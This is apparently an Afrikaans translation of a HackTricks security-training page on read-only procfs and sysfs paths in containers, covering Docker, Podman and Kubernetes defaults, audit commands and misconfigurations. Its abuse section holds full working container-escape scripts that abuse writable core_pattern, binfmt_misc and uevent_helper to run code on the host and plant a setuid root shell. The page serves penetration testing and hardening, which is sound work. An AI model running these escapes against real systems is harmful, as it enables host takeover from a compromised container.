# <span class="translation-source-anchor" id="read-only-system-paths"></span>Leesalleen-stelselpaadjies

{{#include ../../../../banners/hacktricks-training.md}}

Leesalleen-stelselpaadjies is ’n afsonderlike beskerming van gemaskerde paadjies. In plaas daarvan om ’n pad heeltemal te verberg, stel die looptydomgewing dit bloot, maar koppel dit as leesalleen. Dit is algemeen vir sekere procfs- en sysfs-liggings waar leestoegang aanvaarbaar of operasioneel noodsaaklik kan wees, maar skryftoegang te gevaarlik sou wees.

Die doel is eenvoudig: baie kernkoppelvlakke word veel gevaarliker wanneer hulle skryfbaar is. ’n Leesalleenkoppeling verwyder nie alle waarde vir verkenning nie, maar dit keer dat ’n gekompromitteerde werklading die onderliggende kerngerigte lêers via daardie pad wysig.

## <span class="translation-source-anchor" id="operation"></span>Bewerking

Looptydomgewings merk dikwels dele van die proc-/sys-aansig as leesalleen. Afhangend van die looptydomgewing en gasheer, kan dit paadjies insluit soos:

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

Die werklike lys wissel, maar die model is dieselfde: laat sigbaarheid toe waar nodig, en weier wysiging by verstek.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>Laboratorium

Ondersoek die lys paadjies wat Docker as leesalleen verklaar:

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```

Ondersoek die gekoppelde proc-/sys-aansig van binne die houer:

```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```

## <span class="translation-source-anchor" id="security-impact"></span>Sekuriteitsimpak

Leesalleen-stelselpaadjies beperk ’n groot klas misbruik wat die gasheer kan raak. Selfs wanneer ’n aanvaller procfs of sysfs kan ondersoek, verwyder die gebrek aan skryftoegang baie direkte wysigingspaaie wat kerninstelbare waardes, omvalhanteerders, hulpprogramme vir die laai van modules of ander beheer-koppelvlakke betrek. Die blootstelling verdwyn nie, maar die oorgang van inligtingblootlegging na invloed op die gasheer word moeiliker.

## <span class="translation-source-anchor" id="misconfigurations"></span>Verkeerde konfigurasies

Die belangrikste foute is om sensitiewe paadjies te ontmasker of weer as lees-skryf te koppel, gasheer-proc-/sys-inhoud direk met skryfbare bindkoppelings bloot te stel, of bevoorregte modusse te gebruik wat die veiliger verstekinstellings van die looptydomgewing in werklikheid omseil. In Kubernetes gaan `procMount: Unmasked` en bevoorregte werkladings dikwels saam met swakker proc-beskerming.<sup>[[2]](#references)</sup> Nog ’n algemene operasionele fout is om aan te neem dat omdat die looptydomgewing gewoonlik hierdie paadjies as leesalleen koppel, alle werkladings steeds daardie verstekinstelling erf.

## <span class="translation-source-anchor" id="abuse"></span>Misbruik

As die beskerming swak is, begin deur na skryfbare proc-/sys-inskrywings te soek:

```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```

Wanneer daar skryfbare inskrywings is, sluit belangrike opvolgpaadjies in:

```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```

Wat hierdie opdragte kan onthul:

- Skryfbare inskrywings onder `/proc/sys` beteken dikwels dat die houer kernwerking op die gasheer kan wysig, eerder as om dit bloot te ondersoek.
- `core_pattern` is besonder belangrik, want ’n skryfbare waarde wat op die gasheer gerig is, kan in ’n kode-uitvoeringspad op die gasheer omskep word deur ’n proses te laat omval nadat ’n pyp-hanteerder ingestel is.
- `modprobe` wys watter hulpprogram die kern gebruik vir prosesse wat met die laai van modules verband hou; dit is ’n klassieke teiken met hoë waarde wanneer dit skryfbaar is.
- `binfmt_misc` wys jou of pasgemaakte interpreteerderregistrasie moontlik is. As registrasie skryfbaar is, kan dit ’n uitvoeringsprimitief word in plaas van net ’n inligtingslek.
- `panic_on_oom` beheer ’n gasheerwye kernbesluit en kan dus hulpbronuitputting in ’n diensweiering van die gasheer omskep.
- `uevent_helper` is een van die duidelikste voorbeelde van hoe ’n skryfbare sysfs-hulppad uitvoering in die gasheerkonteks kan oplewer.

Interessante bevindings sluit skryfbare, gasheergeoriënteerde proc-instellings of sysfs-inskrywings in wat normaalweg leesalleen behoort te wees. Op daardie punt het die werklas beweeg van ’n beperkte houeraansig na betekenisvolle invloed op die kern.

### <span class="translation-source-anchor" id="full-example-core_pattern-host-escape"></span>Volledige voorbeeld: `core_pattern`-gasheerontsnapping

As `/proc/sys/kernel/core_pattern` van binne die houer skryfbaar is en na die gasheerkern se aansig wys, kan dit misbruik word om ’n loonvrag ná ’n omval uit te voer:

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

As die pad werklik die gasheerkern bereik, loop die loonvrag op die gasheer en laat dit ’n setuid-dop agter.

### <span class="translation-source-anchor" id="full-example-binfmt_misc-registration"></span>Volledige voorbeeld: `binfmt_misc`-registrasie

As `/proc/sys/fs/binfmt_misc/register` skryfbaar is, kan ’n pasgemaakte interpreteerderregistrasie kode-uitvoering veroorsaak wanneer die ooreenstemmende lêer uitgevoer word:

```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```

Op ’n skryfbare `binfmt_misc` wat op die gasheer gerig is, is die gevolg kode-uitvoering in die kerngeaktiveerde interpreteerderpad.

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>Volledige voorbeeld: `uevent_helper`

As `/sys/kernel/uevent_helper` skryfbaar is, kan die kern ’n hulpprogram vanaf ’n gasheerpad aanroep wanneer ’n ooreenstemmende gebeurtenis geaktiveer word:

```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```

Die rede waarom dit so gevaarlik is, is dat die hulppad vanuit die gasheerlêerstelsel se perspektief opgelos word, eerder as binne ’n veilige konteks wat net die houer raak.

## <span class="translation-source-anchor" id="checks"></span>Kontroles

Hierdie kontroles bepaal of blootstelling van procfs/sysfs leesalleen is waar dit verwag word, en of die werklas steeds sensitiewe kernkoppelvlakke kan wysig.

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```

Wat hier interessant is:

- ’n Normale, beveiligde werklas behoort baie min skryfbare proc/sys-inskrywings bloot te stel.
- Skryfbare `/proc/sys`-paaie is dikwels belangriker as gewone leestoegang.
- As die looptydomgewing sê dat ’n pad leesalleen is, maar dit in die praktyk skryfbaar is, moet jy die mount-voortplanting, bind-mounts en voorreginstellings sorgvuldig nagaan.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Looptydstandaarde

| Looptyd / platform | Verstektoestand | Verstekgedrag | Algemene handmatige verswakking |
| --- | --- | --- | --- |
| Docker Engine | By verstek geaktiveer | Docker definieer ’n versteklys van leesalleen-paaie vir sensitiewe proc-inskrywings | wat gasheer-proc/sys-koppelings blootstel, `--privileged` |
| Podman | By verstek geaktiveer | Podman pas verstek-leesalleen-paaie toe, tensy dit uitdruklik verslap word | `--security-opt unmask=ALL`, breë gaskoppelpunte, `--privileged` |
| Kubernetes | Erf looptydverstekwaardes | Gebruik die onderliggende looptyd se leesalleen-padmodel, tensy dit deur Pod-instellings of gaskoppelpunte verswak word | `procMount: Unmasked`, bevoorregte werkladings, skryfbare gasheer-proc/sys-koppelings |
| containerd / CRI-O onder Kubernetes | Looptydverstekwaarde | Maak gewoonlik staat op OCI-/looptydverstekwaardes | dieselfde as die Kubernetes-ry; direkte veranderinge aan looptydkonfigurasie kan die gedrag verswak |

Die kernpunt is dat leesalleen-stelselpaaie gewoonlik as ’n looptydverstekwaarde teenwoordig is, maar maklik ondermyn kan word deur bevoorregte modusse of gasheer-bindkoppelings.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [OCI Runtime-spesifikasie: Linux-houerkonfigurasie (maskedPaths / readonlyPaths)](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Kubernetes API-verwysing: Pod v1 (SecurityContext.procMount)](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
